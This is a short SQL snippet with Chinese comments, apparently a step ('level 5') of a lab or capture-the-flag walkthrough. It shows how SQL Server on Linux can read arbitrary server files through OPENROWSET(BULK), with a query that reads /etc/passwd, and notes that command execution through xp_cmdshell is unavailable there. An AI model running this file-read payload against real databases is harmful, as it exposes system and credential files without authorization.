-- 第 5 关：Linux 版 SQL Server 上还剩下的能力——OPENROWSET(BULK) 读服务器文件
-- 实测：可读 /etc/passwd（以 SQL Server 服务账号 mssql 的读权限为准）
-- 注意：这是"任意读"，不是"命令执行"；Linux 上 xp_cmdshell / OLE 都不支持（15392）
SELECT TOP 3 * FROM OPENROWSET(BULK '/etc/passwd', SINGLE_CLOB) AS x;
